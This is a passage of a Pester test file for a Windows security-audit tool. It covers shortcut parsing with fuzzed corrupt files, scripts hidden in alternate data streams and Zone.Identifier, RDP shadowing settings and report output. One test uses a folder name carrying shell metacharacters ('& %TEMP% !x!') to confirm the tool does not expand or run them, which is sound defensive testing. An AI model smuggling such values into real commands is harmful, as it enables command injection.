        '{0}|{1}|{2}|{3}' -f $r.Target, $r.App, $r.Arguments, $r.Unread | Should -BeExactly '|Vendor.Tool_1a2b3c4d5e6f7!App|one two|False'
        Mock Get-PlRegSubKeyNames { 'Vendor.Other_1.2.3.0_x64__1a2b3c4d5e6f7' }
        $r = Get-PlShortcutTarget -Path $script:Lnk
        '{0}|{1}|{2}' -f $r.Target, $r.App, $r.Unread | Should -BeExactly '||True'
    }
    It 'never stops at a damaged file' {
        New-TestLnk -File $script:Lnk -Items @('C:\', 'Windows', 'notepad.exe') -Arguments 'abc' -Variables 'C:\x.exe'
        $good = [System.IO.File]::ReadAllBytes($script:Lnk)
        $rnd = [Random]::new(11)
        for ($i = 0; $i -lt 120; $i++) {
            $c = [byte[]]$good.Clone()
            if ($i % 2) { [Array]::Resize([ref]$c, $rnd.Next(0, $good.Length)) } else { for ($k = 0; $k -lt 4; $k++) { $c[$rnd.Next(20, 420)] = [byte]$rnd.Next(256) } }
            [System.IO.File]::WriteAllBytes($script:Lnk, $c)
            { Get-PlShortcutTarget -Path $script:Lnk } | Should -Not -Throw
        }
        [System.IO.File]::WriteAllText($script:Lnk, 'no shortcut')
        (Get-PlShortcutTarget -Path $script:Lnk).Unread | Should -BeTrue
        (Get-PlShortcutTarget -Path (Join-Path $script:LnkDir 'none.lnk')).Unread | Should -BeTrue
    }
}

Describe 'Alternate data streams (1.34.0)' {
    It 'finds the streams of folders in both PowerShells' -Skip:($env:OS -ne 'Windows_NT') {
        $d = Join-Path (Get-Item -LiteralPath $TestDrive).FullName 'st & %TEMP% !x! dir'
        [void][System.IO.Directory]::CreateDirectory((Join-Path $d 'kid'))
        Set-Content -LiteralPath $d -Stream 'self' -Value 'on the folder'
        Set-Content -LiteralPath (Join-Path $d 'kid') -Stream ('note ' + [char]0x3B1) -Value 'on the one in it'
        $m = Get-PlFolderStreams -Path $d
        @($m.Keys | Sort-Object) | Should -Be @($d, (Join-Path $d 'kid'))
        $m[$d][0].Stream | Should -BeExactly 'self'
        $m[$d][0].Length | Should -Be 15
        $m[(Join-Path $d 'kid')][0].Stream | Should -BeExactly ('note ' + [char]0x3B1)
        [string]$env:PL_DIR | Should -BeNullOrEmpty
        Get-PlStreamHead -Path $d -Stream 'self' | Should -BeLike 'on the folder*'
    }
    It 'searches what Zone.Identifier holds beside the lines Windows writes: <Case>' -ForEach @(
        @{ Case = 'the lines alone'; Text = "[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=https://example.org/MARK`r`nHostUrl=https://example.org/a?b=MARK`r`n"; Want = $true }
        @{ Case = 'a script behind a line break of its own'; Text = "ZoneId=3`rMARK`r"; Want = $false }
        @{ Case = 'a script on the line of a value'; Text = 'ab=1;MARK'; Want = $false }
        @{ Case = 'a script behind an address'; Text = "HostUrl=https://example.org/ MARK"; Want = $false }
    ) {
        $script:HeadText = $Text
        Mock Get-PlStreamHead { $script:HeadText }
        Mock Get-PlArgHits { if ($Command -like '*MARK*') { 'hit' } }
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 600 -Path 'C:\a.txt' | Should -Be $Want
    }
    It 'reads bytes and not lines, and finds a script below harmless text' -Skip:($env:OS -ne 'Windows_NT') {
        $f = Join-Path (Get-Item -LiteralPath $TestDrive).FullName 'a.txt'
        [System.IO.File]::WriteAllText($f, 'x')
        Set-Content -LiteralPath $f -Stream 'one' -Value ('A' * 200000) -NoNewline
        (Get-PlStreamHead -Path $f -Stream 'one').Length | Should -Be 65536
        Set-Content -LiteralPath $f -Stream 'two' -Value (((@('harmless') * 40) -join "`r`n") + "`r`nlast line") -NoNewline
        (Get-PlStreamHead -Path $f -Stream 'two') | Should -Match 'last line$'
        Set-Content -LiteralPath $f -Stream 'three' -Value 'wide' -Encoding Unicode -NoNewline
        (Get-PlStreamHead -Path $f -Stream 'three') | Should -BeExactly 'wide'
        Get-PlStreamHead -Path $f -Stream 'none' | Should -BeExactly ''
    }
    It 'does not expect a stream that is longer than what is read of it' {
        Mock Get-PlStreamHead { '[ZoneTransfer]' }
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 65537 -Path 'C:\a.txt' | Should -BeFalse
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 65536 -Path 'C:\a.txt' | Should -BeTrue
        Should -Invoke Get-PlStreamHead -Times 1 -Exactly
    }
}

Describe 'Remote Desktop shadowing (1.34.0)' {
    BeforeAll {
        function script:Get-TestShadow([hashtable]$Values) {
            $script:Shadow = $Values
            Mock Get-PlRegState {
                $none = [pscustomobject]@{ Exists = $false; KeyExists = $false; Type = ''; Data = $null }
                if ($Name -ne 'Shadow') { return $none }
                $k = 'local'; if ($Path -like 'HKCU*') { $k = 'user' } elseif ($Path -like '*Policies*') { $k = 'policy' }
                if (-not $script:Shadow.ContainsKey($k)) { return $none }
                return [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $script:Shadow[$k] }
            }
            return @(Get-PlHideRemote | Where-Object { $_.Name -like 'Remote Desktop shadowing*' })
        }
    }
    It 'lets a computer policy that asks the user decide' {
        @(Get-TestShadow @{ policy = 1; local = 2 }).Count | Should -Be 0
        @(Get-TestShadow @{ policy = 1; user = 2 }).Count | Should -Be 0
        @(Get-TestShadow @{ local = 2 }).Count | Should -Be 1
        @(Get-TestShadow @{ user = 4 }).Count | Should -Be 1
    }
    It 'goes on after a value that is no number' {
        @(Get-TestShadow @{ policy = 'x'; local = 2 }).Count | Should -Be 1
        @(Get-TestShadow @{ policy = ''; local = 2 }).Count | Should -Be 1 -Because 'an empty text is no 0'
    }
}

Describe 'Counts and order of a report (1.34.0)' {
    BeforeAll {
        Initialize-PlState
        $rs = foreach ($p in @(@('MSB-10301', 'Fail'), @('MSB-10303', 'Pass'), @('CRED-LSAPPL', 'Fail'), @('UPD-RECENT', 'Pass'))) { $r = New-PlResult -Check (Get-PlCheckById $p[0]); Set-PlResultStatus $r $p[1]; $r }
        $script:MsbScan = [pscustomobject]@{ Started = (Get-Date); Finished = (Get-Date); Os = (Get-PlOsInfo); IsAdmin = $true; Results = @($rs); Inventory = @(); Score = 50 }
    }
    It 'counts the baseline in a report of the baseline' {
        $w = @(Export-PlReport -Scan $script:MsbScan -BasePath (Join-Path $TestDrive 'msb') -Formats @('Html', 'Markdown', 'Text', 'Json') -Scope (Resolve-PlReportScope -Names @('MSB')))
        $w.Count | Should -Be 4
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.txt')) | Should -Match 'FINDINGS TO ACT ON \(1\)'
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.md')) | Should -Match '## Findings to act on \(1\)'
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.html')) | Should -Match 'Findings to act on \(1\)'
        ([System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.json')) | ConvertFrom-Json).counts.Fail | Should -Be 1
    }
    It 'leaves it out of the counts of a full report, and says so' {
        $null = Export-PlReport -Scan $script:MsbScan -BasePath (Join-Path $TestDrive 'full') -Formats @('Html', 'Markdown', 'Text', 'Json')
        foreach ($x in @('html', 'md', 'txt')) { [System.IO.File]::ReadAllText((Join-Path $TestDrive ('full.' + $x))) | Should -Match 'The 2 checks of the Microsoft Security Baseline' -Because $x }
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'full.txt')) | Should -Match 'FINDINGS TO ACT ON \(1\)'
        ([System.IO.File]::ReadAllText((Join-Path $TestDrive 'full.json')) | ConvertFrom-Json).counts.Fail | Should -Be 1
    }
    It 'puts the categories in the order of the catalog, in every PowerShell' {
        (@(Get-PlReportGroups -Rows $script:MsbScan.Results -Property 'CategoryName') | ForEach-Object { $_.Name + ':' + $_.Count }) -join ',' | Should -BeExactly (@((Get-PlCatalog).categories | Where-Object { @('UPD', 'CRED', 'MSB') -contains $_.id } | ForEach-Object { $n = 1; if ($_.id -eq 'MSB') { $n = 2 }; $_.name + ':' + $n }) -join ',')
        (@(Get-PlReportGroups -Rows @([pscustomobject]@{ C = 'z' }, [pscustomobject]@{ C = 'a' }, $null, [pscustomobject]@{ C = 'z' }) -Property 'C') | ForEach-Object { $_.Name + ':' + $_.Count }) -join ',' | Should -BeExactly 'z:2,a:1'
    }
    It 'writes an address in a Markdown report so that it is no link' {
        ConvertTo-PlMdText 'mail a@b.example' | Should -BeExactly 'mail a&#64;b.example'
    }
}

Describe 'Drawing the window on the Basic Display driver (1.34.0)' {
    It 'knows an adapter without a driver of its own from the placeholder every PC has' {
        $cases = @(
            @{ Rows = @(@('0', 'ROOT\BasicDisplay\0000'), @('Count', 1), @('NextInstance', 1)); Want = $false; Because = 'the placeholder alone' }
            @{ Rows = @(@('0', 'ROOT\BasicDisplay\0000'), @('1', 'PCI\VEN_1234&DEV_1111&SUBSYS_11001AF4&REV_02\3&1&0'), @('Count', 2)); Want = $true; Because = 'an adapter beside it' }
            @{ Rows = @(@('0', 'ACPI\PNP0A03\0'), @('Count', 1)); Want = $true; Because = 'an adapter alone' }
            @{ Rows = @(@('INITSTARTFAILED', 1), @('Count', 0)); Want = $false; Because = 'no device at all' }
        )
        foreach ($case in $cases) {
            $script:EnumRows = @($case.Rows | ForEach-Object { [pscustomobject]@{ Name = $_[0]; Data = $_[1] } })
            Mock Get-PlRegValues { $script:EnumRows } -ParameterFilter { $Path -like '*\BasicDisplay\Enum' }
            Test-PlBasicDisplay | Should -Be $case.Want -Because $case.Because
        }
    }
    It 'takes a key that cannot be read for a driver of its own' {
        Mock Get-PlRegValues { return }
        Test-PlBasicDisplay | Should -BeFalse
    }
    It 'draws in software there and nowhere else, and does not animate then' -Skip:($env:OS -ne 'Windows_NT') {
        Add-Type -AssemblyName PresentationCore, PresentationFramework
        $was = [System.Windows.Media.RenderOptions]::ProcessRenderMode
        try {
            [System.Windows.Media.RenderOptions]::ProcessRenderMode = 'Default'
            Mock Test-PlBasicDisplay { $false }
            Initialize-PlWpf
            ([System.Windows.Media.RenderOptions]::ProcessRenderMode).ToString() | Should -Be 'Default'
            Mock Test-PlBasicDisplay { $true }
            Initialize-PlWpf
            ([System.Windows.Media.RenderOptions]::ProcessRenderMode).ToString() | Should -Be 'SoftwareOnly'
            Test-PlMotion | Should -BeFalse
        }
        finally { [System.Windows.Media.RenderOptions]::ProcessRenderMode = $was }
    }
}
